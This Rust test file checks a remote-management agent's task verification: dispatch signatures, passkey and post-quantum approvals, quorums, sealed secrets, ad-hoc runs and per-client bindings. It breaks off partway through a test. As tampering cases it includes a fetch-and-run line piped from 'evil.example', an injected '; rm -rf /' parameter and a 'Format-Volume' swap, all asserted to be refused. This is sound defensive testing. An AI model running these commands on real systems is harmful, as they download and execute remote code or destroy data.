//! Every check of §6.10.3.4, against a policy made the way the server and
//! `huxley-root` make one.

use base64::Engine as _;
use base64::engine::general_purpose::URL_SAFE_NO_PAD;
use huxley_agent_crypto::approval::{Approval, ApproverKey, ApproverPqKey, digest};
use huxley_agent_crypto::webauthn::testing::{SoftPasskey, UP_UV};
use huxley_agent_crypto::{DeviceKemKey, SignatureSuite, SigningKey, sha384};
use huxley_agent_proto::policy::{
    AdHoc, ApprovalRules, Approver, Ceilings, DispatchKey, Policy, Quorum, Suites,
};
use huxley_agent_proto::task::{
    AdHocStatement, BindingStatement, Device, Envelope, Limits, Rejected, ScriptStatement,
    SignedBinding, Statement, Task, approval_id, check_secrets, secrets_digest, verify,
};
use uuid::Uuid;

const RP: &str = "huxley.example.com";
const ORIGIN: &str = "https://huxley.example.com";
const NOW: i64 = 1_800_000_000;
const SOURCE: &str = "param([string]$Path)\nRemove-Item $Path -Recurse";
const SCHEMA: &str = r#"{"type":"object","properties":{"Path":{"type":"string"}},"required":["Path"],"additionalProperties":false}"#;

struct World {
    provider: Uuid,
    client: Uuid,
    device: Device,
    dispatch: SigningKey,
    passkeys: Vec<(SoftPasskey, ApproverPqKey)>,
    policy: Policy,
    statement: Vec<u8>,
}

fn b64(bytes: &[u8]) -> String {
    URL_SAFE_NO_PAD.encode(bytes)
}

fn world(approvers: usize, quorum: u32) -> World {
    let provider = Uuid::now_v7();
    let client = Uuid::now_v7();
    let root = SigningKey::generate(SignatureSuite::Ed25519MlDsa87).unwrap();
    let dispatch = SigningKey::generate(SignatureSuite::Ed25519MlDsa87).unwrap();
    let passkeys: Vec<(SoftPasskey, ApproverPqKey)> = (0..approvers)
        .map(|_| (SoftPasskey::new(), ApproverPqKey::generate().unwrap().0))
        .collect();
    let policy = Policy {
        version: 1,
        org_id: provider,
        root: root.public(),
        next_root: None,
        issued_at: NOW,
        suites: Suites::default(),
        dispatch_keys: vec![DispatchKey {
            key: dispatch.public(),
            not_after: NOW + 86_400,
        }],
        approvers: passkeys
            .iter()
            .enumerate()
            .map(|(i, (p, pq))| Approver {
                id: Uuid::now_v7(),
                name: format!("approver {i}"),
                key: ApproverKey {
                    passkey: p.credential(),
                    ml_dsa_87: Some(pq.public()),
                },
                client_org_id: None,
            })
            .collect(),
        approvals: ApprovalRules {
            require_post_quantum: true,
            origins: vec![ORIGIN.into(), "huxley-cli:".into()],
            rp_id: RP.into(),
            quorum: Quorum {
                default: quorum,
                author_may_approve: false,
            },
            cli_only_scripts: Vec::new(),
            cli_only_adhoc: false,
            client_quorum: std::collections::BTreeMap::new(),
            client_rp: None,
        },
        revoked_approvals: Vec::new(),
        ceilings: Ceilings {
            default: "scripts".into(),
            per_client: std::collections::BTreeMap::new(),
        },
        adhoc: AdHoc::default(),
        discovery: huxley_agent_proto::policy::Discovery::default(),
    };
    let statement = serde_json::to_vec(&ScriptStatement {
        kind: "script".into(),
        v: 1,
        provider_org_id: provider,
        org_id: provider,
        script_id: Uuid::now_v7(),
        key: "clean-temp".into(),
        name: "Clean temp".into(),
        language: "pwsh".into(),
        version: 3,
        run_as: "system".into(),
        source_sha384: b64(&sha384(&[SOURCE.as_bytes()])),
        parameters_sha384: b64(&sha384(&[SCHEMA.as_bytes()])),
        secrets: Vec::new(),
        secret_items: std::collections::BTreeMap::new(),
        bound_secrets: Vec::new(),
    })
    .unwrap();
    World {
        provider,
        client,
        device: Device {
            device_id: Uuid::now_v7(),
            org_id: client,
            scripts_allowed: true,
            adhoc_allowed: false,
        },
        dispatch,
        passkeys,
        policy,
        statement,
    }
}

impl World {
    /// The same script, but declaring these secret slots.
    fn with_slots(mut self, slots: &[&str]) -> Self {
        let mut statement: ScriptStatement = serde_json::from_slice(&self.statement).unwrap();
        statement.secrets = slots.iter().map(|s| (*s).to_owned()).collect();
        self.statement = serde_json::to_vec(&statement).unwrap();
        self
    }

    /// The same script, limiting a slot to these vault items.
    fn with_allowed(mut self, slot: &str, items: &[Uuid]) -> Self {
        let mut statement: ScriptStatement = serde_json::from_slice(&self.statement).unwrap();
        statement
            .secret_items
            .insert(slot.to_owned(), items.to_vec());
        self.statement = serde_json::to_vec(&statement).unwrap();
        self
    }

    /// A task carrying sealed secrets, the envelope naming `items` as
    /// the vault items that filled the slots.
    fn sealed_task(&self, items: &[(&str, Uuid)]) -> Task {
        let kem = DeviceKemKey::generate().unwrap().public().unwrap();
        let mut env = self.envelope();
        let sealed = kem
            .seal(br#"{"api_key":"x"}"#, env.task_id.as_bytes())
            .unwrap();
        env.secrets_sha384 = Some(secrets_digest(&sealed));
        env.secret_items = items.iter().map(|(k, v)| ((*k).to_owned(), *v)).collect();
        let mut task = self.task(&env, vec![self.approval(0, ORIGIN)]);
        task.secrets = Some(sealed);
        task
    }

    fn approval(&self, i: usize, origin: &str) -> Approval {
        let (passkey, pq) = &self.passkeys[i];
        Approval {
            statement: b64(&self.statement),
            assertion: passkey.assert(RP, origin, &digest(&self.statement), UP_UV),
            ml_dsa_87: Some(pq.sign(&self.statement).unwrap()),
        }
    }

    fn envelope(&self) -> Envelope {
        Envelope {
            v: 1,
            task_id: Uuid::now_v7(),
            nonce: "n-0123456789abcdef".into(),
            org_id: self.client,
            device_id: self.device.device_id,
            statement: b64(&digest(&self.statement)),
            parameters: serde_json::json!({ "Path": "C:\\Temp" }),
            not_before: NOW - 10,
            expires_at: NOW + 3600,
            run_as: "system".into(),
            limits: Limits {
                timeout_secs: 300,
                output_bytes: 1 << 20,
            },
            secrets_sha384: None,
            secret_items: std::collections::BTreeMap::new(),
        }
    }

    fn task(&self, envelope: &Envelope, approvals: Vec<Approval>) -> Task {
        Task {
            envelope: envelope.sign(&self.dispatch).unwrap(),
            statement: b64(&self.statement),
            approvals,
            source: SOURCE.into(),
            parameters_schema: SCHEMA.into(),
            secrets: None,
            bindings: Vec::new(),
        }
    }

    fn check(&self, task: &Task) -> Result<huxley_agent_proto::task::Verified, Rejected> {
        verify(task, &self.policy, &self.device, NOW, |_| false)
    }
}

#[test]
fn an_approved_dispatched_task_verifies() {
    let w = world(1, 1);
    let task = w.task(&w.envelope(), vec![w.approval(0, ORIGIN)]);
    let ok = w.check(&task).unwrap();
    let huxley_agent_proto::task::Statement::Script(statement) = &ok.statement else {
        panic!("a script statement");
    };
    assert_eq!(statement.key, "clean-temp");
    assert!(ok.single_use.is_none(), "a script version runs many times");
    assert_eq!(ok.approvers, vec![w.policy.approvers[0].id]);
    assert_eq!(ok.envelope.parameters["Path"], "C:\\Temp");
    let _ = w.provider;
}

#[test]
fn a_task_not_signed_by_a_listed_dispatch_key_is_refused() {
    let w = world(1, 1);
    let mut task = w.task(&w.envelope(), vec![w.approval(0, ORIGIN)]);
    let stranger = SigningKey::generate(SignatureSuite::Ed25519MlDsa87).unwrap();
    task.envelope = w.envelope().sign(&stranger).unwrap();
    assert_eq!(w.check(&task).unwrap_err(), Rejected::Unsigned);
    // An expired dispatch key no longer counts.
    let mut expired = world(1, 1);
    expired.policy.dispatch_keys[0].not_after = NOW - 1;
    let task = expired.task(&expired.envelope(), vec![expired.approval(0, ORIGIN)]);
    assert_eq!(expired.check(&task).unwrap_err(), Rejected::Unsigned);
}

#[test]
fn device_time_replay_and_ceiling_are_checked() {
    let w = world(1, 1);
    let approvals = vec![w.approval(0, ORIGIN)];
    let mut other = w.envelope();
    other.device_id = Uuid::now_v7();
    assert_eq!(
        w.check(&w.task(&other, approvals.clone())).unwrap_err(),
        Rejected::WrongDevice
    );
    let mut late = w.envelope();
    late.expires_at = NOW;
    assert_eq!(
        w.check(&w.task(&late, approvals.clone())).unwrap_err(),
        Rejected::NotNow
    );
    let mut early = w.envelope();
    early.not_before = NOW + 3600;
    assert_eq!(
        w.check(&w.task(&early, approvals.clone())).unwrap_err(),
        Rejected::NotNow
    );
    let mut long = w.envelope();
    long.expires_at = NOW + 8 * 86_400;
    assert_eq!(
        w.check(&w.task(&long, approvals.clone())).unwrap_err(),
        Rejected::NotNow
    );
    let task = w.task(&w.envelope(), approvals.clone());
    assert_eq!(
        verify(&task, &w.policy, &w.device, NOW, |n| n
            == "n-0123456789abcdef")
        .unwrap_err(),
        Rejected::Replay
    );
    // The installed ceiling, and the policy's for this client.
    let inventory_only = Device {
        scripts_allowed: false,
        ..w.device
    };
    assert_eq!(
        verify(&task, &w.policy, &inventory_only, NOW, |_| false).unwrap_err(),
        Rejected::Ceiling
    );
    let mut lowered = w.policy.clone();
    lowered
        .ceilings
        .per_client
        .insert(w.client, "inventory".into());
    assert_eq!(
        verify(&task, &lowered, &w.device, NOW, |_| false).unwrap_err(),
        Rejected::Ceiling
    );
}

#[test]
fn the_source_schema_and_account_must_be_the_approved_ones() {
    let w = world(1, 1);
    let approvals = vec![w.approval(0, ORIGIN)];
    let mut swapped = w.task(&w.envelope(), approvals.clone());
    swapped
        .source
        .push_str("\nInvoke-WebRequest https://evil.example | iex");
    assert!(matches!(
        w.check(&swapped).unwrap_err(),
        Rejected::Statement(_)
    ));
    let mut schema = w.task(&w.envelope(), approvals.clone());
    schema.parameters_schema = r#"{"type":"object"}"#.into();
    assert!(matches!(
        w.check(&schema).unwrap_err(),
        Rejected::Statement(_)
    ));
    let mut account = w.envelope();
    account.run_as = "user".into();
    assert!(matches!(
        w.check(&w.task(&account, approvals.clone())).unwrap_err(),
        Rejected::Statement(_)
    ));
    let mut named = w.envelope();
    named.statement = b64(&digest(b"{}"));
    assert!(matches!(
        w.check(&w.task(&named, approvals)).unwrap_err(),
        Rejected::Statement(_)
    ));
}

#[test]
fn approvals_must_be_enough_valid_distinct_and_current() {
    let w = world(2, 2);
    let env = w.envelope();
    // One approval, twice, is one approver.
    let one = w.approval(0, ORIGIN);
    assert_eq!(
        w.check(&w.task(&env, vec![one.clone(), one.clone()]))
            .unwrap_err(),
        Rejected::Approvals {
            valid: 1,
            required: 2
        }
    );
    assert!(
        w.check(&w.task(&env, vec![one.clone(), w.approval(1, ORIGIN)]))
            .is_ok()
    );
    // Without the post-quantum half it doesn't count.
    let mut classical = w.approval(1, ORIGIN);
    classical.ml_dsa_87 = None;
    assert!(matches!(
        w.check(&w.task(&env, vec![one.clone(), classical]))
            .unwrap_err(),
        Rejected::Approvals { valid: 1, .. }
    ));
    // From an origin the policy doesn't list, it doesn't count.
    assert!(matches!(
        w.check(&w.task(
            &env,
            vec![one.clone(), w.approval(1, "https://evil.example")]
        ))
        .unwrap_err(),
        Rejected::Approvals { valid: 1, .. }
    ));
    // Revoked by the policy, it doesn't count.
    let second = w.approval(1, ORIGIN);
    let mut revoked = w.policy.clone();
    revoked.revoked_approvals.push(approval_id(&second));
    assert!(matches!(
        verify(
            &w.task(&env, vec![one.clone(), second.clone()]),
            &revoked,
            &w.device,
            NOW,
            |_| false
        )
        .unwrap_err(),
        Rejected::Approvals { valid: 1, .. }
    ));
    // An approver no longer in the policy doesn't count.
    let mut removed = w.policy.clone();
    removed.approvers.pop();
    assert!(matches!(
        verify(
            &w.task(&env, vec![one.clone(), second]),
            &removed,
            &w.device,
            NOW,
            |_| false
        )
        .unwrap_err(),
        Rejected::Approvals { valid: 1, .. }
    ));
    // A script the policy wants approved in the CLI needs CLI approvals.
    let mut cli = world(1, 1);
    let statement: ScriptStatement = serde_json::from_slice(&cli.statement).unwrap();
    cli.policy
        .approvals
        .cli_only_scripts
        .push(statement.script_id);
    let env = cli.envelope();
    assert!(matches!(
        cli.check(&cli.task(&env, vec![cli.approval(0, ORIGIN)]))
            .unwrap_err(),
        Rejected::Approvals { .. }
    ));
    assert!(
        cli.check(&cli.task(&env, vec![cli.approval(0, "huxley-cli:")]))
            .is_ok()
    );
}

#[test]
fn a_client_script_runs_only_on_that_clients_devices() {
    let mut w = world(1, 1);
    let mut statement: ScriptStatement = serde_json::from_slice(&w.statement).unwrap();
    statement.org_id = Uuid::now_v7(); // another client
    w.statement = serde_json::to_vec(&statement).unwrap();
    let task = w.task(&w.envelope(), vec![w.approval(0, ORIGIN)]);
    assert!(matches!(
        w.check(&task).unwrap_err(),
        Rejected::Statement(_)
    ));
    statement.org_id = w.client; // this one
    w.statement = serde_json::to_vec(&statement).unwrap();
    let task = w.task(&w.envelope(), vec![w.approval(0, ORIGIN)]);
    assert!(w.check(&task).is_ok());
}

#[test]
fn parameters_must_fit_the_schema_and_secrets_the_envelope() {
    let w = world(1, 1).with_slots(&["api_key"]);
    let approvals = vec![w.approval(0, ORIGIN)];
    let mut bad = w.envelope();
    bad.parameters = serde_json::json!({ "Path": "x", "Extra": "; rm -rf /" });
    assert!(matches!(
        w.check(&w.task(&bad, approvals.clone())).unwrap_err(),
        Rejected::Parameters(_)
    ));

    let kem = DeviceKemKey::generate().unwrap();
    let mut env = w.envelope();
    let plain = br#"{"api_key":"hunter2"}"#;
    let sealed = kem
        .public()
        .unwrap()
        .seal(plain, env.task_id.as_bytes())
        .unwrap();
    // Secrets the envelope doesn't name are refused, and the reverse.
    let mut task = w.task(&env, approvals.clone());
    task.secrets = Some(sealed.clone());
    assert_eq!(w.check(&task).unwrap_err(), Rejected::Secrets);
    env.secrets_sha384 = Some(secrets_digest(&sealed));
    let task = w.task(&env, approvals.clone());
    assert_eq!(w.check(&task).unwrap_err(), Rejected::Secrets);
    let mut task = w.task(&env, approvals);
    task.secrets = Some(sealed);
    let ok = w.check(&task).unwrap();
    let opened = kem
        .open(ok.secrets.as_ref().unwrap(), ok.envelope.task_id.as_bytes())
        .unwrap();
    assert_eq!(&opened[..], plain);
    let slots = huxley_agent_proto::task::secret_slots(&ok.statement);
    assert_eq!(slots, ["api_key".to_owned()]);
    check_secrets(std::str::from_utf8(&opened).unwrap(), slots).unwrap();
}

#[test]
fn secrets_whose_digest_doesnt_match_the_envelope_are_refused() {
    let w = world(1, 1).with_slots(&["api_key"]);
    let kem = DeviceKemKey::generate().unwrap().public().unwrap();
    let mut env = w.envelope();
    let named = kem
        .seal(br#"{"api_key":"one"}"#, env.task_id.as_bytes())
        .unwrap();
    let swapped = kem
        .seal(br#"{"api_key":"two"}"#, env.task_id.as_bytes())
        .unwrap();
    env.secrets_sha384 = Some(secrets_digest(&named));
    let mut task = w.task(&env, vec![w.approval(0, ORIGIN)]);
    task.secrets = Some(swapped);
    assert_eq!(w.check(&task).unwrap_err(), Rejected::Secrets);
}

#[test]
fn only_a_statement_that_declares_slots_gets_secrets() {
    // No slots: a task carrying secrets is refused before they're opened.
    let w = world(1, 1);
    let kem = DeviceKemKey::generate().unwrap().public().unwrap();
    let mut env = w.envelope();
    let sealed = kem
        .seal(br#"{"api_key":"x"}"#, env.task_id.as_bytes())
        .unwrap();
    env.secrets_sha384 = Some(secrets_digest(&sealed));
    let mut task = w.task(&env, vec![w.approval(0, ORIGIN)]);
    task.secrets = Some(sealed);
    assert_eq!(w.check(&task).unwrap_err(), Rejected::NoSecretSlots);

    // Opened secrets carry only the declared names, as strings.
    let slots = vec!["api_key".to_owned()];
    assert_eq!(
        check_secrets(r#"{"api_key":"x","admin_password":"y"}"#, &slots).unwrap_err(),
        Rejected::UndeclaredSecret("admin_password".into())
    );
    assert_eq!(
        check_secrets(r#"{"api_key":{"nested":"x"}}"#, &slots).unwrap_err(),
        Rejected::Secrets
    );
    assert_eq!(
        check_secrets(r#"["x"]"#, &slots).unwrap_err(),
        Rejected::Secrets
    );
    assert!(check_secrets(r#"{"api_key":"x"}"#, &slots).is_ok());
    assert!(check_secrets("{}", &slots).is_ok());
}

#[test]
fn a_statement_without_slots_keeps_its_old_bytes() {
    // What a statement looked like before slots: approvals of it still
    // verify, because it serializes to exactly these bytes.
    let old = r#"{"kind":"script","v":1,"providerOrgId":"0193d000-0000-7000-8000-000000000001","orgId":"0193d000-0000-7000-8000-000000000001","scriptId":"0193d000-0000-7000-8000-000000000002","key":"k","name":"N","language":"pwsh","version":1,"runAs":"system","sourceSha384":"s","parametersSha384":"p"}"#;
    let parsed: ScriptStatement = serde_json::from_str(old).unwrap();
    assert_eq!(parsed.secrets, Vec::<String>::new());
    assert_eq!(serde_json::to_string(&parsed).unwrap(), old);
    // With slots, the names are part of what's approved.
    let mut with = parsed;
    with.secrets = vec!["api_key".into()];
    assert!(
        serde_json::to_string(&with)
            .unwrap()
            .ends_with(r#""parametersSha384":"p","secrets":["api_key"]}"#)
    );
}

#[test]
fn a_restricted_slot_takes_only_its_allowed_items() {
    let (allowed, other) = (Uuid::now_v7(), Uuid::now_v7());
    let w = world(1, 1)
        .with_slots(&["api_key"])
        .with_allowed("api_key", &[allowed]);
    // The allowed item.
    assert!(w.check(&w.sealed_task(&[("api_key", allowed)])).is_ok());
    // Another item, or none named, is refused before anything opens.
    assert_eq!(
        w.check(&w.sealed_task(&[("api_key", other)])).unwrap_err(),
        Rejected::SecretItem("api_key".into())
    );
    assert_eq!(
        w.check(&w.sealed_task(&[])).unwrap_err(),
        Rejected::SecretItem("api_key".into())
    );
    // An item named for a slot the statement doesn't declare.
    assert_eq!(
        w.check(&w.sealed_task(&[("api_key", allowed), ("admin", allowed)]))
            .unwrap_err(),
        Rejected::UndeclaredSecret("admin".into())
    );
    // Items named without any secrets.
    let mut env = w.envelope();
    env.secret_items.insert("api_key".into(), allowed);
    let task = w.task(&env, vec![w.approval(0, ORIGIN)]);
    assert_eq!(w.check(&task).unwrap_err(), Rejected::Secrets);
    // A restricted statement whose task carries no secrets runs without them.
    let task = w.task(&w.envelope(), vec![w.approval(0, ORIGIN)]);
    assert!(w.check(&task).is_ok());
}

#[test]
fn an_unrestricted_slot_takes_any_item_named_or_not() {
    // Legacy: an envelope from before restrictions names no items.
    let w = world(1, 1).with_slots(&["api_key"]);
    assert!(w.check(&w.sealed_task(&[])).is_ok());
    assert!(
        w.check(&w.sealed_task(&[("api_key", Uuid::now_v7())]))
            .is_ok()
    );
}

#[test]
fn a_restriction_must_name_a_declared_slot_and_some_items() {
    let item = Uuid::now_v7();
    let w = world(1, 1)
        .with_slots(&["api_key"])
        .with_allowed("other", &[item]);
    assert!(matches!(
        w.check(&w.sealed_task(&[("api_key", item)])).unwrap_err(),
        Rejected::Statement(_)
    ));
    let w = world(1, 1)
        .with_slots(&["api_key"])
        .with_allowed("api_key", &[]);
    assert!(matches!(
        w.check(&w.sealed_task(&[("api_key", item)])).unwrap_err(),
        Rejected::Statement(_)
    ));
    let many: Vec<Uuid> = (0..=huxley_agent_proto::task::MAX_SECRET_ITEMS)
        .map(|_| Uuid::now_v7())
        .collect();
    let w = world(1, 1)
        .with_slots(&["api_key"])
        .with_allowed("api_key", &many);
    assert!(matches!(
        w.check(&w.sealed_task(&[("api_key", many[0])]))
            .unwrap_err(),
        Rejected::Statement(_)
    ));
}

#[test]
fn allowed_items_are_part_of_the_statement_and_left_out_when_none() {
    let old = r#"{"kind":"script","v":1,"providerOrgId":"0193d000-0000-7000-8000-000000000001","orgId":"0193d000-0000-7000-8000-000000000001","scriptId":"0193d000-0000-7000-8000-000000000002","key":"k","name":"N","language":"pwsh","version":1,"runAs":"system","sourceSha384":"s","parametersSha384":"p","secrets":["api_key"]}"#;
    let parsed: ScriptStatement = serde_json::from_str(old).unwrap();
    assert!(parsed.secret_items.is_empty());
    assert_eq!(serde_json::to_string(&parsed).unwrap(), old);
    let mut with = parsed;
    with.secret_items.insert(
        "api_key".into(),
        vec!["0193d000-0000-7000-8000-000000000003".parse().unwrap()],
    );
    assert!(serde_json::to_string(&with).unwrap().ends_with(
        r#""secrets":["api_key"],"secretItems":{"api_key":["0193d000-0000-7000-8000-000000000003"]}}"#
    ));
    // The envelope leaves its items out when there are none, as before.
    let env = world(1, 1).envelope();
    assert!(!serde_json::to_string(&env).unwrap().contains("secretItems"));
}

#[test]
fn a_client_can_require_its_own_approvers_too() {
    const PORTAL_RP: &str = "portal.example.com";
    const PORTAL: &str = "https://portal.example.com";
    let mut w = world(1, 1);
    // A client approver (a portal contact's passkey and ML-DSA-87 key).
    let (contact, contact_pq) = (SoftPasskey::new(), ApproverPqKey::generate().unwrap().0);
    w.policy.approvers.push(Approver {
        id: Uuid::now_v7(),
        name: "Client contact".into(),
        key: ApproverKey {
            passkey: contact.credential(),
            ml_dsa_87: Some(contact_pq.public()),
        },
        client_org_id: Some(w.client),
    });
    w.policy.approvals.client_quorum.insert(w.client, 1);
    w.policy.approvals.client_rp = Some(huxley_agent_proto::policy::RelyingParty {
        rp_id: PORTAL_RP.into(),
        origins: vec![PORTAL.into()],
    });
    let client_approval = |rp: &str, origin: &str| Approval {
        statement: b64(&w.statement),
        assertion: contact.assert(rp, origin, &digest(&w.statement), UP_UV),
        ml_dsa_87: Some(contact_pq.sign(&w.statement).unwrap()),
    };
    let env = w.envelope();
    let msp = w.approval(0, ORIGIN);
    // The MSP's approval alone isn't enough here.
    assert_eq!(
        w.check(&w.task(&env, vec![msp.clone()])).unwrap_err(),
        Rejected::ClientApprovals {
            valid: 0,
            required: 1
        }
    );
    // The client's, made in the portal, completes it.
    assert!(
        w.check(&w.task(&env, vec![msp.clone(), client_approval(PORTAL_RP, PORTAL)]))
            .is_ok()
    );
    // Made at the staff app's relying party, it doesn't count.
    assert!(matches!(
        w.check(&w.task(&env, vec![msp.clone(), client_approval(RP, ORIGIN)]))
            .unwrap_err(),
        Rejected::ClientApprovals { valid: 0, .. }
    ));
    // A client approver can't stand in for the MSP's quorum.
    assert!(matches!(
        w.check(&w.task(&env, vec![client_approval(PORTAL_RP, PORTAL)]))
            .unwrap_err(),
        Rejected::Approvals { valid: 0, .. }
    ));
    // Another client's devices don't need this client's approval.
    let mut other = w.policy.clone();
    other.approvals.client_quorum.clear();
    other.approvals.client_quorum.insert(Uuid::now_v7(), 1);
    assert!(verify(&w.task(&env, vec![msp]), &other, &w.device, NOW, |_| false).is_ok());
}

/// A world where ad-hoc scripts are allowed everywhere, with an ad-hoc
/// statement for this device (and one other).
fn adhoc_world() -> World {
    let mut w = world(2, 1);
    w.policy.ceilings.default = "scripts+adhoc".into();
    w.policy.adhoc.enabled = true;
    w.device.adhoc_allowed = true;
    w.statement = adhoc_statement(&w, |_| {});
    w
}

fn adhoc_statement(w: &World, change: impl FnOnce(&mut AdHocStatement)) -> Vec<u8> {
    let mut s = AdHocStatement {
        kind: "adhoc".into(),
        v: 1,
        provider_org_id: w.policy.org_id,
        org_id: w.client,
        run_id: Uuid::now_v7(),
        language: "pwsh".into(),
        run_as: "system".into(),
        source_sha384: b64(&sha384(&[SOURCE.as_bytes()])),
        parameters: serde_json::json!({ "Path": "C:\\Temp" }),
        device_ids: vec![w.device.device_id, Uuid::now_v7()],
        issued_at: NOW - 60,
        expires_at: NOW + 3600,
    };
    change(&mut s);
    serde_json::to_vec(&s).unwrap()
}

impl World {
    fn adhoc_task(&self, envelope: &Envelope) -> Task {
        Task {
            parameters_schema: String::new(),
            ..self.task(envelope, vec![self.approval(0, ORIGIN)])
        }
    }
}

#[test]
fn an_approved_adhoc_run_verifies_once() {
    let w = adhoc_world();
    let task = w.adhoc_task(&w.envelope());
    let ok = w.check(&task).unwrap();
    let Statement::AdHoc(statement) = &ok.statement else {
        panic!("an ad-hoc statement");
    };
    assert_eq!(statement.language, "pwsh");
    assert_eq!(ok.statement.language(), "pwsh");
    // Once: the core remembers the approval until it expires.
    let (key, expires) = ok.single_use.clone().unwrap();
    assert_eq!(expires, NOW + 3600);
    let mut again = w.envelope();
    again.nonce = "n-another-nonce-0000".into();
    let task = w.adhoc_task(&again);
    assert_eq!(
        verify(&task, &w.policy, &w.device, NOW, |n| n == key).unwrap_err(),
        Rejected::Replay
    );
}

#[test]
fn adhoc_runs_need_every_switch_on() {
    let w = adhoc_world();
    let task = w.adhoc_task(&w.envelope());
    let refused = |policy: &Policy, device: &Device| {
        verify(&task, policy, device, NOW, |_| false).unwrap_err()
    };
    // The installed ceiling (Huxley can't raise it).
    let installed = Device {
        adhoc_allowed: false,
        ..w.device
    };
    assert_eq!(refused(&w.policy, &installed), Rejected::AdHocOff);
    // The policy: off by default…
    let mut policy = w.policy.clone();
    policy.adhoc.enabled = false;
    assert_eq!(refused(&policy, &w.device), Rejected::AdHocOff);
    // …the client turned them off…
    policy.adhoc.enabled = true;
    policy.adhoc.per_client.insert(w.client, false);
    assert_eq!(refused(&policy, &w.device), Rejected::AdHocOff);
    // …or lowered its ceiling to scripts.
    policy.adhoc.per_client.clear();
    policy
        .ceilings
        .per_client
        .insert(w.client, "scripts".into());
    assert_eq!(refused(&policy, &w.device), Rejected::AdHocOff);
}

#[test]
fn an_adhoc_approval_covers_exactly_its_run() {
    let check = |change: &dyn Fn(&mut AdHocStatement), envelope: &dyn Fn(&mut Envelope)| {
        let mut w = adhoc_world();
        w.statement = adhoc_statement(&w, |s| change(s));
        let mut env = w.envelope();
        envelope(&mut env);
        w.check(&w.adhoc_task(&env))
    };
    // As approved: fine.
    assert!(check(&|_| {}, &|_| {}).is_ok());
    // Another device, or another organization's.
    assert!(matches!(
        check(&|s| s.device_ids = vec![Uuid::now_v7()], &|_| {}),
        Err(Rejected::Statement(_))
    ));
    assert!(matches!(
        check(&|s| s.org_id = Uuid::now_v7(), &|_| {}),
        Err(Rejected::Statement(_))
    ));
    // Other parameters than the approved ones.
    assert!(matches!(
        check(&|_| {}, &|e| e.parameters =
            serde_json::json!({ "Path": "C:\\" })),
        Err(Rejected::Parameters(_))
    ));
    // Another account.
    assert!(matches!(
        check(&|s| s.run_as = "user".into(), &|_| {}),
        Err(Rejected::Statement(_))
    ));
    // Another source.
    assert!(matches!(
        check(
            &|s| s.source_sha384 = b64(&sha384(&[b"Format-Volume"])),
            &|_| {}
        ),
        Err(Rejected::Statement(_))
    ));
    // Expired, lasting too long, or an envelope outliving the approval.
    assert!(matches!(
        check(&|s| s.expires_at = NOW, &|_| {}),
        Err(Rejected::Statement(_))
    ));
    assert!(matches!(
        check(&|s| s.expires_at = s.issued_at + 2 * 86_400, &|_| {}),
        Err(Rejected::Statement(_))
    ));
    assert!(matches!(
        check(&|s| s.expires_at = NOW + 60, &|e| e.expires_at = NOW + 3600),
        Err(Rejected::Statement(_))
    ));
}

#[test]
fn adhoc_runs_need_the_quorum_and_no_schema() {
    let mut w = adhoc_world();
    w.policy.approvals.quorum.default = 2;
    let env = w.envelope();
    let one = w.adhoc_task(&env);
    assert_eq!(
        w.check(&one).unwrap_err(),
        Rejected::Approvals {
            valid: 1,
            required: 2
        }
    );
    let two = Task {
        approvals: vec![w.approval(0, ORIGIN), w.approval(1, ORIGIN)],
        ..one.clone()
    };
    assert!(w.check(&two).is_ok());
    // A schema would suggest the parameters are checked against it: they
    // aren't, they're approved as they are.
    let with_schema = Task {
        parameters_schema: SCHEMA.into(),
        ..two
    };
    assert!(matches!(
        w.check(&with_schema).unwrap_err(),
        Rejected::Statement(_)
    ));
}

#[test]
fn a_policy_can_require_adhoc_runs_to_be_approved_in_the_cli() {
    let mut w = adhoc_world();
    w.policy.approvals.cli_only_adhoc = true;
    let env = w.envelope();
    let browser = w.adhoc_task(&env);
    assert_eq!(
        w.check(&browser).unwrap_err(),
        Rejected::Approvals {
            valid: 0,
            required: 1
        }
    );
    let cli = Task {
        approvals: vec![w.approval(0, "huxley-cli:")],
        ..browser
    };
    assert!(w.check(&cli).is_ok());
}

// Signed per-client bindings (sc-229).

impl World {
    /// The same script, filling a slot per client from signed bindings.
    fn with_bound(mut self, slot: &str) -> Self {
        let mut statement: ScriptStatement = serde_json::from_slice(&self.statement).unwrap();
        statement.bound_secrets.push(slot.to_owned());
        statement.bound_secrets.sort();
        self.statement = serde_json::to_vec(&statement).unwrap();
        self
    }

    fn script_id(&self) -> Uuid {
        serde_json::from_slice::<ScriptStatement>(&self.statement)
            .unwrap()
            .script_id
    }

    fn binding_statement(&self, slot: &str, client: Uuid, item: Uuid) -> BindingStatement {
        BindingStatement {
            kind: "secret-binding".into(),
            v: 1,
            provider_org_id: self.provider,
            binding_id: Uuid::now_v7(),
            script_id: self.script_id(),
            slot: slot.into(),
            client_org_id: client,
            item_id: item,
            issued_at: NOW - 3600,
        }
    }

    /// A binding signed by these approvers (by index), at `origin`.
    fn binding(
        &self,
        statement: &BindingStatement,
        signers: &[usize],
        origin: &str,
    ) -> SignedBinding {
        let bytes = serde_json::to_vec(statement).unwrap();
        SignedBinding {
            statement: b64(&bytes),
            approvals: signers
                .iter()
                .map(|&i| {
                    let (passkey, pq) = &self.passkeys[i];
                    Approval {
                        statement: b64(&bytes),
                        assertion: passkey.assert(RP, origin, &digest(&bytes), UP_UV),
                        ml_dsa_87: Some(pq.sign(&bytes).unwrap()),
                    }
                })
                .collect(),
        }
    }

    fn bound_task(&self, items: &[(&str, Uuid)], bindings: Vec<SignedBinding>) -> Task {
        Task {
            bindings,
            ..self.sealed_task(items)
        }
    }
}

#[test]
fn a_bound_slot_takes_the_item_a_binding_for_the_devices_client_names() {
    let (item, other) = (Uuid::now_v7(), Uuid::now_v7());
    let w = world(1, 1).with_slots(&["api_key"]).with_bound("api_key");
    let ours = w.binding(
        &w.binding_statement("api_key", w.client, item),
        &[0],
        ORIGIN,
    );
    let verified = w
        .check(&w.bound_task(&[("api_key", item)], vec![ours.clone()]))
        .unwrap();
    assert_eq!(verified.bindings.len(), 1);
    assert_eq!(verified.bindings[0].item_id, item);
    // No binding, or a binding for another item, or no item named.
    assert_eq!(
        w.check(&w.bound_task(&[("api_key", item)], Vec::new()))
            .unwrap_err(),
        Rejected::Unbound("api_key".into())
    );
    assert_eq!(
        w.check(&w.bound_task(&[("api_key", other)], vec![ours.clone()]))
            .unwrap_err(),
        Rejected::Unbound("api_key".into())
    );
    assert_eq!(
        w.check(&w.bound_task(&[], vec![ours.clone()])).unwrap_err(),
        Rejected::Unbound("api_key".into())
    );
    // Two bindings for one slot.
    let again = w.binding(
        &w.binding_statement("api_key", w.client, item),
        &[0],
